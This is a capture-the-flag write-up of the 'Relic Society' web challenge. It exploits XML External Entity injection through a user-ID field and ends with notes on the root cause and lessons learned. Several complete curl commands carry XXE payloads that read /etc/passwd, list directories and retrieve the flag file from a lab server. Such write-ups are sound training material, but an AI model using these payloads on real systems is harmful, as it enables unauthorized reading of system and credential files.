# SAFCTF — Archived (XXE) — "Relic Society"

- **Category:** Web
- **Vulnerability:** XML External Entity (XXE) Injection

This was a Web challenge, an XXE injection hiding behind a "Fetch User Data" form that just wanted a numeric User ID. The page source gave it away: the frontend built the XML client-side and POSTed it to `/fetch_user` with `Content-Type: application/xml`, and it did no escaping of the input at all:

```js
const requestXml = `<request><id>${userId}</id></request>`;
```

## Fumbling with the form first

I started by trying IDs 1–4 through the UI, which all came back valid and everything else came back empty. That looked like a plain IDOR, so I went down that road for a bit before realizing it was a red herring — the real bug was XXE.

My first injection attempt went straight into the browser form field:

```
1</id></request><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><request><id>&xxe;</id></request>
```

That got me `{"message":"Invalid input"}`, the server's generic error for malformed XML. The reason is that the JS template appends its own closing tags after whatever I typed, so my `</id></request>` prefixes collided with the real ones. Fair enough — I'll just skip the form.

## Bypassing the form with a raw POST

Once I sent the XML myself with curl, the XXE worked on the first try and `/etc/passwd` came back inside the `<id>` tag:

```bash
curl -s -X POST http://54.72.82.22:8230/fetch_user \
  -H "Content-Type: application/xml" \
  --data '<?xml version="1.0"?>
<!DOCTYPE request [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<request><id>&xxe;</id></request>'
```

## Hunting for the flag file

Now came the boring part. I guessed the usual paths, and each one just returned "Invalid input" (file not found):

```bash
# Guessed common paths — all failed with "Invalid input" (file not found)
curl -s -X POST http://54.72.82.22:8230/fetch_user \
  -H "Content-Type: application/xml" \
  --data '<?xml version="1.0"?>
<!DOCTYPE request [<!ENTITY xxe SYSTEM "file:///home/ctfuser/flag.txt">]>
<request><id>&xxe;</id></request>'

curl -s -X POST http://54.72.82.22:8230/fetch_user \
  -H "Content-Type: application/xml" \
  --data '<?xml version="1.0"?>
<!DOCTYPE request [<!ENTITY xxe SYSTEM "file:///app/flag.txt">]>
<request><id>&xxe;</id></request>'

# Listed a directory instead of reading a file:
curl -s -X POST http://54.72.82.22:8230/fetch_user \
  -H "Content-Type: application/xml" \
  --data '<?xml version="1.0"?>
<!DOCTYPE request [<!ENTITY xxe SYSTEM "file:///home/ctfuser/">]>
<request><id>&xxe;</id></request>'
# → revealed: .bash_logout, .bashrc, .profile, app.jar (no flag here)

# Listed the filesystem root directly:
curl -s -X POST http://54.72.82.22:8230/fetch_user \
  -H "Content-Type: application/xml" \
  --data '<?xml version="1.0"?>
<!DOCTYPE request [<!ENTITY xxe SYSTEM "file:///">]>
<request><id>&xxe;</id></request>'
# → revealed: flag8b9d5b8e264a.txt sitting at the filesystem root
```

The trick that unstuck me was listing directories instead of reading files. The home directory only had `.bash_logout`, `.bashrc`, `.profile` and `app.jar` — no flag there — but listing the filesystem root exposed `flag8b9d5b8e264a.txt`. Then it was just a matter of reading it:

```bash
curl -s -X POST http://54.72.82.22:8230/fetch_user \
  -H "Content-Type: application/xml" \
  --data '<?xml version="1.0"?>
<!DOCTYPE request [<!ENTITY xxe SYSTEM "file:///flag8b9d5b8e264a.txt">]>
<request><id>&xxe;</id></request>'
```

> **Note:** the original notes did not record the flag string returned by this
> final request; only the flag filename (`/flag8b9d5b8e264a.txt`) is preserved.

## What actually broke

The backend parsed client-supplied XML without disabling external entity resolution, so an entity could point at any local file — or at a directory — and get read back to me. That's the whole vulnerability: arbitrary local file reads and directory listings through the `<id>` field.

## What I took from it

- Don't get married to the first bug you see; the IDOR-shaped behavior was a decoy and the XXE was the real thing.
- If a form's JS adds closing tags around your input, stop fighting the form and talk to the endpoint directly.
- When you can't guess a file path, list directories with a `file://` entity and walk the filesystem.
- Write the flag down when you see it — I only kept the filename and lost the actual value.
